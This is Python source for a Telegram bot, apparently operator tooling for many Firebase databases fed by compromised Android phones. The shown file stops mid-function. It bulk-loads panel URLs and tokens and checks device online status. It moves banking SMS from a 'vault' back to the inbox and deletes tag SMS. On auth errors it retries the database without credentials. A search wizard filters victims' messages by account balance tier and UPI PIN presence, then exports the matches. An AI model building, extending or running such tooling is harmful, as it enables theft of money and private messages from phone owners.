#!/usr/bin/env python3
"""Panel manager: bulk Firebase add, /db /clean /on, Virtus-style scan UI."""
from __future__ import annotations

import asyncio
import logging
import os
import time
from io import BytesIO
from dataclasses import dataclass, field
from urllib.parse import urlparse

import httpx
from dotenv import load_dotenv
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.error import BadRequest
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from firebase_client import FirebaseDevices
from job_runner import cancel_heavy_task, heavy_job_running, spawn_heavy_job, telegram_retry
from txt_parser import FirebasePanel, UploadConfig, is_plausible_auth, parse_txt
from panel_filter import filter_alive_panels, panel_is_reachable
from panel_search import SearchOpts, parse_search_command, run_bank_search
from access_control import (
    authorize,
    bootstrap_from_env,
    is_authorized,
    is_owner,
    list_authorized,
    revoke,
)
from panel_store import clear_chat_panels, load_chat_panels, save_chat_panels
from worker_pool import MAX_PARALLEL_CHATS, PANEL_CONCURRENCY, WorkerPool

load_dotenv()

logging.basicConfig(
    format="%(asctime)s %(name)s %(levelname)s %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("device-manager-bot")

TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "").strip()
ONLINE_THRESHOLD = int(os.getenv("ONLINE_THRESHOLD_SEC", "600"))
DEFAULT_DEVICES_PATH = os.getenv("DEVICES_PATH", "devices").strip("/") or "devices"
MAX_PANELS_PER_FILE = int(os.getenv("MAX_PANELS_PER_FILE", "15000"))
SKIP_DEAD_PANELS = os.getenv("SKIP_DEAD_PANELS", "1").lower() not in ("0", "false", "no")
_validate_default = "1" if SKIP_DEAD_PANELS else "0"
VALIDATE_ON_ADD = os.getenv("VALIDATE_ON_ADD", _validate_default).lower() not in (
    "0",
    "false",
    "no",
)
PANEL_JOB_TIMEOUT = float(os.getenv("PANEL_JOB_TIMEOUT_SEC", "18"))
FIREBASE_FETCH_TIMEOUT = float(os.getenv("FIREBASE_FETCH_TIMEOUT_SEC", "12"))
SCAN_PANEL_TIMEOUT = float(os.getenv("SCAN_PANEL_TIMEOUT_SEC", "22"))
SCAN_BANK_RESTORE = os.getenv("SCAN_BANK_RESTORE", "1").lower() not in ("0", "false", "no")
HEAVY_PANEL_WARN = int(os.getenv("HEAVY_PANEL_WARN", "6000"))
CLEAN_SKIP_DEAD_ABOVE = int(os.getenv("CLEAN_SKIP_DEAD_ABOVE", "8000"))
CLEAN_GATHER_BATCH = int(os.getenv("CLEAN_GATHER_BATCH", "100"))

ALL_PANELS_KEY = "all_panels"
GLOBAL_CFG_KEY = "global_cfg"
SELECTED_KEY = "selected_panel"


def _chat_id(update: Update) -> int | None:
    chat = update.effective_chat
    return chat.id if chat else None


def _allowed(update: Update) -> bool:
    cid = _chat_id(update)
    return cid is not None and is_authorized(cid)


async def _deny(update: Update) -> None:
    msg = (
        "🚫 **Access nahi** — bina authorize bot nahi chalega.\n\n"
        "Apna ID owner ko bhejo: `/myid`\n"
        "Owner: `/auth <id>`"
    )
    if update.message:
        await update.message.reply_text(msg, parse_mode="Markdown")
    elif update.callback_query:
        await update.callback_query.answer("Access nahi — /myid", show_alert=True)


async def _require_auth(update: Update) -> bool:
    if _allowed(update):
        return True
    await _deny(update)
    return False


async def cmd_myid(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_chat:
        return
    cid = update.effective_chat.id
    user = update.effective_user
    name = user.full_name if user else "—"
    await update.message.reply_text(
        f"👤 **{name}**\n🆔 Chat ID: `{cid}`\n\nOwner ko ye ID bhejo.",
        parse_mode="Markdown",
    )


async def cmd_auth(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_chat:
        return
    if not _allowed(update):
        await _deny(update)
        return
    owner_id = update.effective_chat.id
    if not is_owner(owner_id):
        await update.message.reply_text("Sirf **owner** naye bande authorize kar sakta hai.")
        return
    target: int | None = None
    if context.args:
        arg = context.args[0].strip()
        if arg.lstrip("-").isdigit():
            target = int(arg)
    if target is None and update.message.reply_to_message:
        u = update.message.reply_to_message.from_user
        if u:
            target = u.id
    if target is None:
        await update.message.reply_text(
            "Usage:\n"
            "`/auth 123456789`\n"
            "ya kisi ke message par **reply** karke `/auth`"
        )
        return
    if authorize(target):
        await update.message.reply_text(f"✅ Authorized: `{target}`", parse_mode="Markdown")
    else:
        await update.message.reply_text("Pehle se authorized / owner hai.")


async def cmd_unauth(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_chat:
        return
    if not is_owner(update.effective_chat.id):
        await update.message.reply_text("Sirf owner.")
        return
    if not context.args or not context.args[0].lstrip("-").isdigit():
        await update.message.reply_text("`/unauth <chat_id>`", parse_mode="Markdown")
        return
    tid = int(context.args[0])
    if revoke(tid):
        await update.message.reply_text(f"🚫 Removed: `{tid}`", parse_mode="Markdown")
    else:
        await update.message.reply_text("Nahi mila / owner remove nahi hota.")


async def cmd_users(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_chat:
        return
    if not is_owner(update.effective_chat.id):
        await update.message.reply_text("Sirf owner.")
        return
    owners, users = list_authorized()
    lines = ["**Owner:** " + ", ".join(f"`{x}`" for x in sorted(owners))]
    lines.append("**Authorized:**")
    if users:
        lines.extend(f"`{x}`" for x in sorted(users))
    else:
        lines.append("_koi nahi_")
    await update.message.reply_text("\n".join(lines), parse_mode="Markdown")


def _short_label(url: str) -> str:
    return (urlparse(url).netloc.split(".")[0] or url)[:28]


@dataclass
class StoredPanel:
    url: str
    auth: str | None
    label: str
    device_count: int | None = None


@dataclass
class Session:
    config: UploadConfig
    panels: list[StoredPanel] = field(default_factory=list)

    def firebase_at(self, index: int) -> FirebaseDevices:
        p = self.panels[index]
        path = self.config.devices_path or DEFAULT_DEVICES_PATH
        return FirebaseDevices(p.url, p.auth, path, timeout=FIREBASE_FETCH_TIMEOUT)


def _hydrate_panels_from_disk(
    context: ContextTypes.DEFAULT_TYPE, chat_id: int
) -> list[StoredPanel]:
    if context.chat_data.get(ALL_PANELS_KEY):
        return context.chat_data[ALL_PANELS_KEY]
    raw, cfg = load_chat_panels(chat_id)
    if not raw:
        return []
    panels = [
        StoredPanel(
            url=x["url"],
            auth=x.get("auth"),
            label=x.get("label") or _short_label(x["url"]),
            device_count=x.get("device_count"),
        )
        for x in raw
    ]
    context.chat_data[ALL_PANELS_KEY] = panels
    if cfg:
        context.chat_data[GLOBAL_CFG_KEY] = cfg
    return panels


def _persist_panels(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    merged: list[StoredPanel],
    cfg: UploadConfig,
) -> None:
    save_chat_panels(
        chat_id,
        [
            {
                "url": p.url,
                "auth": p.auth,
                "label": p.label,
                "device_count": p.device_count,
            }
            for p in merged
        ],
        cfg.devices_path,
        cfg.device_ids,
    )


def _context_chat_id(context: ContextTypes.DEFAULT_TYPE) -> int | None:
    chat = getattr(context, "effective_chat", None)
    if chat is not None:
        return chat.id
    update = getattr(context, "update", None)
    if update and update.effective_chat:
        return update.effective_chat.id
    return None


def _session_chat_id(
    update: Update | None, context: ContextTypes.DEFAULT_TYPE
) -> int | None:
    if update and update.effective_chat:
        return update.effective_chat.id
    return _context_chat_id(context)


def _get_session(
    context: ContextTypes.DEFAULT_TYPE, update: Update | None = None
) -> Session | None:
    chat_id = _session_chat_id(update, context)
    panels: list[StoredPanel] = []
    if chat_id is not None:
        panels = _hydrate_panels_from_disk(context, chat_id)
    if not panels:
        panels = context.chat_data.get(ALL_PANELS_KEY) or []
    if not panels:
        return None
    cfg: UploadConfig | None = context.chat_data.get(GLOBAL_CFG_KEY)
    if cfg is None:
        cfg = UploadConfig(panels=[], devices_path=None, device_ids=[])
    return Session(config=cfg, panels=panels)


def _sanitize_panel(p: StoredPanel) -> StoredPanel:
    if p.auth and not is_plausible_auth(p.auth):
        return StoredPanel(
            url=p.url, auth=None, label=p.label, device_count=p.device_count
        )
    return p


def _merge_panels(
    existing: list[StoredPanel], incoming: list[StoredPanel]
) -> tuple[list[StoredPanel], int]:
    by_url = {p.url.rstrip("/"): _sanitize_panel(p) for p in existing}
    new_n = 0
    for p in incoming:
        sp = _sanitize_panel(p)
        key = sp.url.rstrip("/")
        if key not in by_url:
            new_n += 1
        by_url[key] = sp
    return list(by_url.values()), new_n


def _panels_from_cfg(cfg: UploadConfig) -> list[StoredPanel]:
    out: list[StoredPanel] = []
    for p in cfg.panels:
        out.append(
            StoredPanel(url=p.url.rstrip("/"), auth=p.auth, label=_short_label(p.url))
        )
    return out


def _panel_select_menu(panels: list[StoredPanel]) -> InlineKeyboardMarkup:
    rows = []
    show = panels[:25]
    for i, p in enumerate(show):
        rows.append(
            [InlineKeyboardButton(f"{i + 1}) {p.label}", callback_data=f"sel:{i}")]
        )
    if len(panels) > 25:
        rows.append(
            [InlineKeyboardButton(f"… +{len(panels) - 25} more (use /on scan)", callback_data="nav:noop")]
        )
    rows.append(
        [InlineKeyboardButton("🧹 Clean ALL tags (sab FB)", callback_data="act:tagsall")]
    )
    rows.append([InlineKeyboardButton("🔎 /on scan menu", callback_data="nav:onmenu")])
    return InlineKeyboardMarkup(rows)


def _action_menu(panel_index: int) -> InlineKeyboardMarkup:
    p = str(panel_index)
    return InlineKeyboardMarkup(
        [
            [InlineKeyboardButton("Clean device", callback_data=f"act:clean:{p}")],
            [InlineKeyboardButton("Clean ALL tags", callback_data=f"act:tags:{p}")],
            [InlineKeyboardButton("Online / Offline", callback_data=f"act:status:{p}")],
            [InlineKeyboardButton("← Firebase list", callback_data="nav:panels")],
        ]
    )


def _on_status_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("🟢 Online", callback_data="scan:online"),
                InlineKeyboardButton("⚫ Offline", callback_data="scan:offline"),
            ],
            [InlineKeyboardButton("🔄 Both (mix)", callback_data="scan:both")],
            [
                InlineKeyboardButton(
                    "⚡ Scan + auto clean tags/dummy", callback_data="scan:both:clean"
                )
            ],
            [
                InlineKeyboardButton(
                    "📄 Bank search (buttons)", callback_data="nav:searchwiz"
                )
            ],
        ]
    )


SEARCH_WIZ_KEY = "search_wiz"


def _search_wizard_reset(context: ContextTypes.DEFAULT_TYPE) -> dict:
    w: dict = {}
    context.user_data[SEARCH_WIZ_KEY] = w
    return w


def _search_wizard_get(context: ContextTypes.DEFAULT_TYPE) -> dict:
    return context.user_data.setdefault(SEARCH_WIZ_KEY, {})


def _search_wizard_opts(w: dict) -> SearchOpts:
    st = w.get("st", "online")
    opts = SearchOpts(avl_bal=w.get("avl_bal", True), bank_only=True)
    if st == "offline":
        opts.online, opts.offline, opts.both_status = False, True, False
    elif st == "both":
        opts.both_status, opts.online, opts.offline = True, False, False
    else:
        opts.online, opts.offline, opts.both_status = True, False, False
    opts.days = int(w.get("days", 1))
    opts.pin_both = w.get("pin", "both") != "no"
    opts.tier = str(w.get("tier", "low_high"))
    if opts.tier == "mixed_all":
        opts.avl_bal = False
    return opts


def _search_step1_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("🟢 Online", callback_data="swiz:st:online"),
                InlineKeyboardButton("⚫ Offline", callback_data="swiz:st:offline"),
            ],
            [InlineKeyboardButton("🔄 Both status", callback_data="swiz:st:both")],
        ]
    )


def _search_step2_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("1 Day", callback_data="swiz:days:1"),
                InlineKeyboardButton("3 Days", callback_data="swiz:days:3"),
                InlineKeyboardButton("7 Days", callback_data="swiz:days:7"),
            ],
            [
                InlineKeyboardButton("15 Days", callback_data="swiz:days:15"),
                InlineKeyboardButton("30 Days", callback_data="swiz:days:30"),
                InlineKeyboardButton("All time", callback_data="swiz:days:0"),
            ],
        ]
    )


def _search_step3_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("🔐 With PIN", callback_data="swiz:pin:with"),
                InlineKeyboardButton("❌ Without", callback_data="swiz:pin:without"),
            ],
            [InlineKeyboardButton("🔄 Both (mix)", callback_data="swiz:pin:both")],
        ]
    )


def _search_step4_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [InlineKeyboardButton("💰 2K–50K avl/bal", callback_data="swiz:tier:low_high")],
            [
                InlineKeyboardButton("📈 30K–90L", callback_data="swiz:tier:high_low"),
                InlineKeyboardButton("🔀 Mixed all", callback_data="swiz:tier:mixed_all"),
            ],
            [InlineKeyboardButton("🏦 Bank 70K+", callback_data="swiz:tier:bank70k")],
            [InlineKeyboardButton("⚡ START SEARCH", callback_data="swiz:go")],
        ]
    )


def _search_export_menu() -> InlineKeyboardMarkup:
    """Entry: panel-search style wizard."""
    return _search_step1_keyboard()


async def _search_wizard_show_step(
    message,
    n_panels: int,
    step: int,
    context: ContextTypes.DEFAULT_TYPE,
) -> None:
    w = _search_wizard_get(context)
    head = f"🔎 **Search** · avl/bal & bank\n📁 **{n_panels}** loaded Firebase\n\n"
    if step == 1:
        body = "**Step 1/4** — Online ya offline devices?"
        kb = _search_step1_keyboard()
    elif step == 2:
        st = {"online": "🟢 Online", "offline": "⚫ Offline", "both": "🔄 Both"}.get(
            w.get("st", "online"), "🟢 Online"
        )
        body = f"Status: {st}\n\n**Step 2/4** — Kitne din purane SMS?"
        kb = _search_step2_keyboard()
    elif step == 3:
        days = w.get("days", 1)
        day_lbl = "All time" if days == 0 else f"Last {days} day(s)"
        body = f"Days: **{day_lbl}**\n\n**Step 3/4** — UPI PIN filter?"
        kb = _search_step3_keyboard()
    else:
        tier_lbl = {
            "low_high": "2K–50K avl/bal",
            "high_low": "30K–90L",
            "mixed_all": "Mixed all",
            "bank70k": "Bank 70K+",
        }.get(w.get("tier", "low_high"), "2K–50K")
        body = (
            f"Tier: **{tier_lbl}**\n\n"
            "**Step 4/4** — Balance range tap karo, phir **START SEARCH**"
        )
        kb = _search_step4_keyboard()
    await message.edit_text(head + body, parse_mode="Markdown", reply_markup=kb)


async def _callback_busy_guard(
    q, context: ContextTypes.DEFAULT_TYPE, job_kind: str = "search"
) -> bool:
    if heavy_job_running(context, job_kind):
        await q.answer(f"Pehle /cancel — {job_kind} chal rahi hai", show_alert=True)
        return True
    return False


async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    if cancel_heavy_task(context):
        await update.message.reply_text(
            "⏹ Sab jobs cancel — **5 sec** wait.\n"
            "`/clean db/all` · `/search`"
        )
    else:
        await update.message.reply_text("Abhi koi scan/clean/search nahi chal rahi.")


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    await update.message.reply_text(
        "**Panel Bot**\n\n"
        "📂 Har `.txt` → **purani list + nayi** (total badhta rahega)\n"
        "`/db` · `/on` · `/clean` · `/myid` · owner: `/auth` `/users`\n\n"
        "`/clean db/all` · `/search` (alag) · dead skip · vault SMS wapas_",
        parse_mode="Markdown",
    )


async def cmd_clearlist(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.effective_chat or not await _require_auth(update):
        return
    cid = update.effective_chat.id
    context.chat_data.pop(ALL_PANELS_KEY, None)
    context.chat_data.pop(GLOBAL_CFG_KEY, None)
    clear_chat_panels(cid)
    await update.message.reply_text("🗑 List clear. Ab nayi `.txt` se start karo.")


async def cmd_db(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    cid = update.effective_chat.id
    panels = _hydrate_panels_from_disk(context, cid)
    if not panels:
        await update.message.reply_text("📂 Abhi koi Firebase loaded nahi.\n\n`.txt` + `addtxt` bhejo.")
        return
    await update.message.reply_text(
        f"📊 **Total: {len(panels)}** Firebase\n"
        "_Nayi file bhejoge to isi total mein **add** hoga_",
        parse_mode="Markdown",
        reply_markup=_panel_select_menu(panels),
    )


async def cmd_on(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    sess = _get_session(context, update)
    if not sess:
        await update.message.reply_text(
            "Pehle **`.txt` file** bhejo (clip → file).\n"
            "Load hone ke baad `/on` / `/clean`."
        )
        return
    await update.message.reply_text(
        f"🔎 **Scan** · saari loaded Firebase ({len(sess.panels)})\n\n"
        "**Step 1** — Device status tap karo:",
        parse_mode="Markdown",
        reply_markup=_on_status_menu(),
    )


def _parse_clean_invocation(args: list[str]) -> tuple[bool, bool]:
    """Return (should_run, force_big_list)."""
    raw = " ".join(args).lower().replace("_", "/").strip()
    if not raw:
        return False, False
    if raw in ("go", "force"):
        return True, True
    if "all" in raw or raw in ("db", "db/all", "dball"):
        return True, True
    if raw.startswith("db/") or "db/all" in raw:
        return True, True
    return True, "go" in raw or "force" in raw


async def cmd_clean(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    sess = _get_session(context, update)
    if not sess:
        await update.message.reply_text("Pehle Firebase load karo (txt / addtxt).")
        return
    should_run, force = _parse_clean_invocation(context.args or [])
    if not should_run:
        await telegram_retry(
            lambda: update.message.reply_text(
                "**Deep clean** (dummy, tags, vault SMS wapas)\n\n"
                "`/clean db/all` — saari loaded Firebase\n"
                "`/clean go` — 6000+ list force\n\n"
                "**Search alag:** `/search` (clean ke baad chala sakte ho)\n"
                "Roko: `/cancel`",
                parse_mode="Markdown",
            )
        )
        return
    if heavy_job_running(context, "clean"):
        await telegram_retry(
            lambda: update.message.reply_text(
                "⏳ **Clean** pehle se chal raha hai — `/cancel` · phir `/clean db/all`.",
                parse_mode="Markdown",
            )
        )
        return
    n_clean = len(sess.panels)
    if n_clean > HEAVY_PANEL_WARN and not force:
        await telegram_retry(
            lambda: update.message.reply_text(
                f"⚠️ **{n_clean}** Firebase — poora clean VPS ko slow kar sakta hai.\n\n"
                "Pehle **`/search`** / chhoti list try karo.\n"
                "Phir bhi clean: **`/clean go`**\n"
                "Rokna: **`/cancel`**",
                parse_mode="Markdown",
            )
        )
        return
    msg = await telegram_retry(
        lambda: update.message.reply_text(
            f"🧹 **Clean db/all** — **{n_clean}** Firebase…\n"
            "_Vault → inbox · phir `/search` se SMS milegi_",
            parse_mode="Markdown",
        )
    )
    chat_id = update.effective_chat.id

    async def run(client):
        await _run_full_clean(context, chat_id, msg, sess, client)

    spawn_heavy_job(context, chat_id, msg, run, job_kind="clean")


async def cmd_set(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    if context.args:
        await _handle_txt_content(update, context, " ".join(context.args))
        return
    await update.message.reply_text("**.txt** bhejo (caption `addtxt`)")

async def _run_full_clean(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    status_msg,
    sess: Session,
    client: httpx.AsyncClient,
) -> None:
    t0 = time.time()
    devices_fixed = failed = skipped_timeout = skipped_dead = spam_deleted = vault_restored = 0
    devices_path = sess.config.devices_path or DEFAULT_DEVICES_PATH
    explicit = sess.config.device_ids
    pool: WorkerPool = context.application.bot_data["pool"]
    n = len(sess.panels)
    done = 0
    state_lock = asyncio.Lock()

    async def _panel_clean(fb: FirebaseDevices) -> tuple[int, int, int, int]:
        return await fb.full_panel_clean(client, explicit)

    async def _clean_fb(fb: FirebaseDevices) -> tuple[int, int]:
        return await asyncio.wait_for(_panel_clean(fb), timeout=PANEL_JOB_TIMEOUT)

    check_dead = SKIP_DEAD_PANELS and n <= CLEAN_SKIP_DEAD_ABOVE

    async def one_panel(i: int) -> None:
        nonlocal done, devices_fixed, failed, skipped_timeout, skipped_dead, spam_deleted, vault_restored
        p = sess.panels[i]
        ok = False
        patch_n = sd = vr = 0
        is_dead = False
        try:
            async with pool.panel_sem:
                if check_dead:
                    try:
                        alive = await asyncio.wait_for(
                            panel_is_reachable(
                                client,
                                FirebasePanel(url=p.url, auth=p.auth),
                                devices_path,
                            ),
                            timeout=5.0,
                        )
                    except asyncio.TimeoutError:
                        alive = True
                    if not alive:
                        skipped_dead += 1
                        is_dead = True
                        return
                fb = sess.firebase_at(i)
                try:
                    _total, patch_n, sd, vr = await _clean_fb(fb)
                    ok = True
                except asyncio.TimeoutError:
                    skipped_timeout += 1
                    log.warning("clean timeout %s", fb.base_url)
                except httpx.HTTPStatusError as e:
                    code = e.response.status_code
                    if fb.auth and code in (401, 403, 423):
                        fb_open = FirebaseDevices(
                            fb.base_url,
                            None,
                            fb.devices_path,
                            FIREBASE_FETCH_TIMEOUT,
                        )
                        try:
                            _total, patch_n, sd, vr = await _clean_fb(fb_open)
                            ok = True
                        except asyncio.TimeoutError:
                            skipped_timeout += 1
                        except Exception as e2:
                            log.warning("clean failed %s: %s", fb.base_url, e2)
                    else:
                        log.warning("clean failed %s: %s", fb.base_url, e)
                except Exception as e:
                    log.warning("clean failed %s: %s", fb.base_url, e)
        finally:
            async with state_lock:
                done += 1
                if ok:
                    devices_fixed += patch_n
                    spam_deleted += sd
                    vault_restored += vr
                elif not is_dead:
                    failed += 1

    async def progress_tick() -> None:
        last_d = -1
        stall_ticks = 0
        while done < n:
            try:
                async with state_lock:
                    d, fix, dead, slow = (
                        done,
                        devices_fixed,
                        skipped_dead,
                        skipped_timeout,
                    )
                if d == last_d:
                    stall_ticks += 1
                else:
                    stall_ticks = 0
                    last_d = d
                note = (
                    "\n_slow Firebase — max "
                    f"{int(PANEL_JOB_TIMEOUT)}s per DB, phir skip_"
                    if stall_ticks >= 15
                    else ""
                )
                await status_msg.edit_text(
                    f"🧹 **{d}/{n}** DB · 👷 **{PANEL_CONCURRENCY}**\n"
                    f"🔧 fix: **{fix}** · skip: **{slow}**"
                    + (f" · dead: **{dead}**" if dead else "")
                    + note,
                    parse_mode="Markdown",
                )
            except Exception:
                pass
            await asyncio.sleep(1)

    try:
        await status_msg.edit_text(
            f"🧹 **db/all** · **{n}** DB · **{PANEL_CONCURRENCY}** parallel…"
        )
        tick = asyncio.create_task(progress_tick())
        for batch_start in range(0, n, CLEAN_GATHER_BATCH):
            batch_end = min(batch_start + CLEAN_GATHER_BATCH, n)
            await asyncio.gather(
                *[one_panel(i) for i in range(batch_start, batch_end)],
                return_exceptions=True,
            )
        tick.cancel()
        try:
            await tick
        except asyncio.CancelledError:
            pass
        elapsed = int(time.time() - t0)
        extra = []
        if failed:
            extra.append(f"err DB: **{failed}**")
        if skipped_timeout:
            extra.append(f"slow skip: **{skipped_timeout}**")
        if skipped_dead:
            extra.append(f"dead skip: **{skipped_dead}**")
        tail = " · ".join(extra)
        body = (
            f"✅ **Done** · clean\n\n"
            f"📂 DB **{n - failed}/{n}**"
            + (f" · {tail}" if tail else "")
            + f"\n🔧 Devices fix: **{devices_fixed}**\n"
            f"🗑️ Spam/tag SMS del: **{spam_deleted}**\n"
            f"↩️ Vault SMS restore: **{vault_restored}**\n"
            f"📱 Online/offline **same**\n"
            f"⏱️ {elapsed}s"
        )
        await status_msg.edit_text(body, parse_mode="Markdown")
    except Exception as e:
        log.exception("clean")
        await context.bot.send_message(chat_id, f"Clean error: {e}")


async def _run_bank_search(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    status_msg,
    sess: Session,
    opts: SearchOpts,
    client: httpx.AsyncClient,
) -> None:
    panels = [(p.url, p.auth) for p in sess.panels]
    last_edit = 0.0

    async def on_progress(prog) -> None:
        nonlocal last_edit
        now = time.time()
        if now - last_edit < 1.2 and prog.panels_done != prog.panels_total:
            return
        last_edit = now
        try:
            await status_msg.edit_text(
                f"🔎 Search **{prog.panels_done}/{prog.panels_total}** DB\n"
                f"match devices: **{prog.matched}**"
            )
        except Exception:
            pass

    try:
        await status_msg.edit_text(f"🔎 Bank search · **{len(panels)}** panels…")
        text, stats = await run_bank_search(
            panels, opts, ONLINE_THRESHOLD, client, on_progress
        )
        fname = f"sms_avlbal_bank_{int(time.time())}.txt"
        doc = BytesIO(text.encode("utf-8"))
        doc.name = fname
        await status_msg.edit_text(
            f"✅ **Search done**\n"
            f"📄 Devices: **{stats['devices']}** · SMS: **{stats['sms']}**\n"
            f"📂 DB: **{stats['panels_done']}/{stats['panels_total']}**"
        )
        await context.bot.send_document(
            chat_id,
            document=doc,
            filename=fname,
            caption="📄 AVL/BAL & BANK — panel-search format",
        )
    except Exception as e:
        log.exception("search")
        await context.bot.send_message(chat_id, f"Search error: {e}")


async def cmd_search(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not await _require_auth(update):
        return
    sess = _get_session(context, update)
    if not sess:
        await update.message.reply_text("Pehle **`.txt` file** bhejo (Firebase list).")
        return
    raw = update.message.text or "/search"
    if heavy_job_running(context, "search"):
        await telegram_retry(
            lambda: update.message.reply_text(
                "⏳ **Search** pehle se chal rahi hai — `/cancel` · phir dubara `/search`.\n"
                "_(Clean alag chal sakta hai)_",
                parse_mode="Markdown",
            )
        )
        return
    if raw.strip() in ("/search", "/searchbank"):
        _search_wizard_reset(context)
        n_panels = len(sess.panels)
        await telegram_retry(
            lambda: update.message.reply_text(
                f"🔎 **Search** · avl/bal & bank\n"
                f"📁 **{n_panels}** loaded Firebase\n\n"
                "**Step 1/4** — Online ya offline devices?\n\n"
                "_Cmd: `/search avl/bal, bank online`_",
                parse_mode="Markdown",
                reply_markup=_search_step1_keyboard(),
            )
        )
        return
    opts = parse_search_command(raw)
    n_panels = len(sess.panels)
    start_line = "🔎 Search start…"
    if n_panels > 4000:
        start_line = (
            f"🔎 Search · **{n_panels}** DB (lamba chalega, counter aata rahega)…"
        )
    msg = await telegram_retry(lambda: update.message.reply_text(start_line))
    chat_id = update.effective_chat.id

    async def run(client):
        await _run_bank_search(context, chat_id, msg, sess, opts, client)

    spawn_heavy_job(context, chat_id, msg, run, job_kind="search")


async def _run_scan(
    context: ContextTypes.DEFAULT_TYPE,
    chat_id: int,
    status_msg,
    sess: Session,
    mode: str,
    auto_clean: bool,
    client: httpx.AsyncClient,
) -> None:
    t0 = time.time()
    dbs_done = 0
    dev_total = online = offline = 0
    pool: WorkerPool = context.application.bot_data["pool"]
    filter_label = {"online": "🟢 Online", "offline": "⚫ Offline", "both": "🔄 Both"}.get(
        mode, mode
    )
    n = len(sess.panels)
    scan_done = 0
    sms_restored = 0
    sms_devices = 0
    scan_lock = asyncio.Lock()
    explicit = sess.config.device_ids

    async def _status(fb: FirebaseDevices):
        return await fb.status_report(client, sess.config.device_ids, ONLINE_THRESHOLD)

    async def _scan_panel(fb: FirebaseDevices) -> list:
        try:
            return await _status(fb)
        except httpx.HTTPStatusError as e:
            if fb.auth and e.response.status_code in (401, 403, 423):
                fb_open = FirebaseDevices(fb.base_url, None, fb.devices_path, fb.timeout)
                try:
                    return await _status(fb_open)
                except Exception:
                    return []
            return []
        except Exception:
            return []

    skipped_dead_scan = 0
    devices_path = sess.config.devices_path or DEFAULT_DEVICES_PATH
    scan_check_dead = SKIP_DEAD_PANELS and n <= CLEAN_SKIP_DEAD_ABOVE

    async def one_db(i: int) -> tuple[int, int, int]:
        nonlocal scan_done, skipped_dead_scan, sms_restored, sms_devices
        out = (0, 0, 0)
        try:
            async with pool.panel_sem:
                if scan_check_dead:
                    p = sess.panels[i]
                    try:
                        alive = await asyncio.wait_for(
                            panel_is_reachable(
                                client,
                                FirebasePanel(url=p.url, auth=p.auth),
                                devices_path,
                            ),
                            timeout=6.0,
                        )
                    except asyncio.TimeoutError:
                        alive = True
                    if not alive:
                        skipped_dead_scan += 1
                        return out
                fb = sess.firebase_at(i)
                if SCAN_BANK_RESTORE:
                    try:
                        dn, sr = await asyncio.wait_for(
                            fb.restore_bank_sms_panel(client, explicit),
                            timeout=SCAN_PANEL_TIMEOUT,
                        )
                        async with scan_lock:
                            sms_devices += dn
                            sms_restored += sr
                    except asyncio.TimeoutError:
                        log.warning("bank sms restore timeout %s", fb.base_url)
                rows = await asyncio.wait_for(
                    _scan_panel(fb), timeout=SCAN_PANEL_TIMEOUT
                )
            on = off = 0
            for _, st, _, _pw in rows:
                if mode == "online":
                    if st == "online":
                        on += 1
                elif mode == "offline":
                    if st != "online":
                        off += 1
                else:
                    if st == "online":
                        on += 1
                    else:
                        off += 1
            if mode == "online":
                out = on, on, 0
            elif mode == "offline":
                out = off, 0, off
            else:
                out = len(rows), on, off
        except asyncio.TimeoutError:
            log.warning("scan timeout panel %s", sess.panels[i].url)
        finally:
            async with scan_lock:
                scan_done += 1
        return out

    async def scan_tick() -> None:
        while scan_done < n:
            try:
                async with scan_lock:
                    d, dt, on, off = scan_done, dev_total, online, offline
                    sr, sd = sms_restored, sms_devices
                await status_msg.edit_text(
                    f"⏳ **{d}/{n}** DB · 👷 **{PANEL_CONCURRENCY}**\n"
                    f"📱 **{dt}** · 🟢 **{on}** · ⚫ **{off}**\n"
                    f"🏦 bank SMS restore: **{sr}** ({sd} dev)"
                )
            except Exception:
                pass
            await asyncio.sleep(1)

    try:
        await status_msg.edit_text(
            f"🔎 Scan · **{n}** DB\n"
            f"🏦 Har DB: **bank SMS** vault → inbox restore…"
        )

        async def collect(i: int) -> None:
            nonlocal dbs_done, dev_total, online, offline
            r = await one_db(i)
            total, on, off = r
            async with scan_lock:
                dbs_done += 1
                dev_total += total
                online += on
                offline += off

        tick = asyncio.create_task(scan_tick())
        await asyncio.gather(*[collect(i) for i in range(n)], return_exceptions=True)
        tick.cancel()
        try:
            await tick
        except asyncio.CancelledError:
            pass

        if auto_clean:
            await status_msg.edit_text("🧹 Scan done — auto clean tags + dummy…")
            await _run_full_clean(context, chat_id, status_msg, sess, client)
            return

        elapsed = int(time.time() - t0)
